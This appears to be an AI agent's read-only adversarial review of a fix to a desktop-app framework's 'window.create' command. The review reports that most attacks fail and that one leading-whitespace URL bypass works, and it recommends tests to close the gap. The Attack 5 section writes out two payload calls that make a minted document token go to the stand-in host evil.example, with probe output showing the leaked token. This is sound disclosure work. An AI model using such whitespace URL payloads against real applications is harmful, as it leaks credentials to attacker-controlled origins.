# Adversarial review — the `window.create` fix

Read-only review against the uncommitted tree on `main`. No source, test, config or doc other than
this report was changed. No gate, GUI or e2e was run. Every claim below was read in this turn; the
two URL probes were read-only in-process calls to `createWindowPlugin(...).commands.create` and
`new URL`, not an exploit program.

## Verdict

**Bypass found (narrow).** The capability boundary itself holds: I could not construct a call where
a page gains a label whose grants exceed its own, and the seed is no longer reachable from a page.
But the URL half of the fix is bypassable with one leading whitespace character: a page-supplied
foreign / protocol-relative URL receives the freshly minted document token, which contradicts
`docs/plan/sec-fix/report-window.md:20` and the claim in `site/app/docs/guides/window/page.mdx:29`
and `src/plugins/window-create-token.test.ts:42-54` that a foreign origin never receives a token.
The token is bound to a label that passed the subset check, so this is a credential leak to a
foreign origin, **not** a demonstrated privilege escalation.

## Attack 1 — every entry point into the seed path

Ran `rg -n "currentBridgeToken|withToken|seeds|setBridgeToken" src/`, accounted for every hit.

- `currentBridgeToken` has only its definition and one internal caller
  (`src/bridge/window-identity.ts:59,73`); no plugin reads it. `setBridgeToken` is production-written
  at `src/runtime.ts:155` and is now write-only in the built-app path.
- `withToken` has two production callers: `src/plugins/window-create.ts:130` (the minted token from
  `authority.mint`, never the seed) and `src/app-windows.ts:43` (`bridge.token`, configured windows
  only, reached from `app.run()` and not from an invoke body).
- `src/bridge/server/handler.ts:33` is `state.seedTokens ?? new Set([state.token])`; `StartBridgeOptions`
  (`src/bridge/server/types.ts:17-36`) has no `seedTokens`, so the only seed is the process token.
  `src/bridge/server/handler.ts:63` therefore cannot mint for a page-chosen label from a document
  token. `mintDocumentToken` tokens are never seeds (`src/bridge/server/document-tokens.ts:48-54`).
- `setBridgeToken` under `crust dev` is `undefined` (`src/runtime.ts:155`), so the dev page's injected
  token is not a seed.
- Result: **failed**. The seed stays host-only.

## Attack 2 — policy placement

- `src/bridge/server/invoke.ts:106-109` is the only `windowCreate` injection, gated on the exact key
  `window.create` and on `windowPolicy !== undefined`; `src/bridge/server.ts:61,73` always builds and
  passes the policy, so a bridge-routed create always sees it.
- `src/plugins/window.ts:81-82` forwards the context unchanged; its command table (`:80-145`) has no
  `open`/legacy alias that creates a window. `rg -n "createWindowCommand|createWindowPlugin" src/`
  shows the only production call of `createWindowCommand` at `src/plugins/window.ts:82`.
- `app.invoke` is the in-process app-calls-itself path (`src/bridge/server/invoke.ts:49`); a third-party
  handler calling `createWindowCommand` without a context gets no token
  (`src/plugins/window-create-token.test.ts:140-145`) and the child document answers 401
  (`src/bridge/server/handler.ts:49-55`), so it cannot mint authority either.
- Result: **failed**.

## Attack 3 — the subset test

Read `src/bridge/server/window-create-policy.ts:40-48`, `src/bridge/server/capabilities.ts:98-107`,
`src/plugins/network-match.ts:23-45`, `src/bridge/server/actions.ts:31-43`.

- Caller `*` (`capabilities.ts:48`): `grantsWithin` returns true for any declared label, but `*` really
  allows every action at invoke time, so nothing is gained.
- Empty grants: a label absent from `grants` gets `actionsFor() === []`
  (`capabilities.ts:106`), so `.every()` is vacuously true and the label is creatable
  (`window-create-policy.ts:45-47`). Harmless: the child token is bound to that grantless label
  (`document-tokens.ts:48-54`) and `capabilities.allows` finds no patterns for it (`capabilities.ts:100-104`).
- Pattern-vs-pattern: `allows(caller, targetPattern)` matches the caller's pattern against the target
  pattern **as a literal action** (`capabilities.ts:100-104`, `network-match.ts:23-45`). Probe cases:
  caller `app:*` vs target `app:secret` passes and the caller really holds that action; caller
  `app:greet` vs target `app:*` is refused because the literal strings differ; caller `*` passes and
  holds everything. Case folding is off (`capabilities.ts:72`). I found no inverting pattern pair.
- Result: **failed** on the boundary. Worth a second pair of eyes on the vacuous-empty-grants case only
  if config can gain grants at runtime — it cannot (`src/bridge/server.ts:51`, compiled once).

## Attack 4 — the mint

- One mint (`src/bridge/server/document-tokens.ts:48-54`) shared by document route, runtime and the
  child create; every result is a non-seeding ledger entry. `src/bridge/server/handler.ts:63` rejects
  it as a seed. No second code path appends a seed (attack 1).
- `src/bridge/window-create-recursion.test.ts:40-77` really asserts HTTP 400, the typed
  `unauthorized-label` body, and no `create:admin:` adapter call — not merely that a promise resolved.
- Result: **failed**.

## Attack 5 — the URL — successful bypass

`parseCreate` stores `url` byte-exact; it does not trim (`src/plugins/window-args.ts:132-137`).
`src/plugins/window-create.ts:79` detects "own" with `/^[a-zA-Z][a-zA-Z0-9+.-]*:/` and
`/^[\\/][\\/]/`; both are anchored at byte 0. `isBridgeOrigin` (`src/bridge/window-identity.ts:90-97`)
also parses without normalising a leading space. WHATWG `new URL` (and WebKit) strips leading
whitespace before resolving.

Smallest call sequence (page holding `window:create` and a declared `child` label):

```
window.create({ label: "child", url: " https://evil.example/x" })
window.create({ label: "child", url: " //evil.example/x" })
```

Measured with a read-only in-process probe (validator stub returning no refusal, `mint() === "child-token"`):

```
" https://evil.example/x" -> "create:child:-x-:-: https://evil.example/x?window=child&token=child-token"
" //evil.example/x"       -> "create:child:-x-:-: //evil.example/x?window=child&token=child-token"
```

Control cases behave as claimed: `"https://evil.example/x"` and `"//evil.example/x"` pass through
untouched, and bridge-owned `//host` paths are refused (`src/plugins/window-create.ts:87-104`).
URL resolution probe: `new URL(" https://evil.example/x", base).href === "https://evil.example/x"`
and `new URL(" //evil.example/x", base).href === "http://evil.example/x"`. So the minted token is
delivered to the foreign origin in both variants.

Test that should have caught it: `src/plugins/window-create-token.test.ts:42-54`
("a foreign origin never receives the token") — its fixture URL has no leading whitespace, so it
passes while the one-character variant fails. Add the same case with a leading space and tab for both
the foreign-scheme and protocol-relative forms; also assert `parseCreate` rejects or normalises any
URL whose first non-whitespace byte starts a scheme or `//`.

## Attack 6 — regression / refusal delivery

- The refusal reaches the page as data, not a hang: `authorityFailure` returns a typed `WindowFailure`
  (`src/plugins/window-create.ts:27-43,113-114`), `resultStatus` maps the unmapped code to 400
  (`src/bridge/server/failure-status.ts:47-55`), and `src/bridge/window-authority.test.ts:117-125`
  asserts status 400, the typed body, no adapter call and no mint.
- **Regression:** declared-window enforcement breaks shipped examples and docs.
  `examples/multi-window/public/app.js:1-6` creates `scout` at runtime, but
  `examples/multi-window/crust.config.ts:10-25` declares only `main` and `inspector`, so
  `src/bridge/server/window-create-policy.ts:63` answers `undeclared-window`. The same gap the
  author recorded for the e2e fixture (`docs/plan/sec-fix/report-window.md:69-73`) exists in
  `scripts/window/fixture/config.ts:31-34` versus `scripts/window/checks/creates.ts:68-75`
  (`absolute`, and `relative`). `site/app/docs/guides/window/page.mdx:21-29` documents creating
  `second` while its config at line 9 declares only `main`; line 29 still says "seed token", which is
  no longer what the code appends (`src/plugins/window-create.ts:118-121`).

## Tests passing for the wrong reason

- `src/bridge/window-authority.test.ts:113` calls `setBridgeToken(bridge.token, bridge.url)`; that line
  no longer affects the test because the seed is not read in `window-create.ts`. The hole-catcher at
  `:110-126` still proves the label refusal correctly, but it no longer proves anything about the
  seed; that is carried solely by `src/plugins/window-create-token.test.ts:26-40`.
- `src/bridge/window-authority.test.ts:34-39` gives `worker` and `child` identical grants, so its happy
  path (`:143-174`) only proves the equality case of the subset check, not a strict subset. Recursion
  `src/bridge/window-create-recursion.test.ts:18` likewise gives `worker` and `child` the same grant.
  A strict-subset allowed case (caller broader than child) is untested; the pattern reasoning in
  attack 3 suggests it is safe, but a test would pin it.
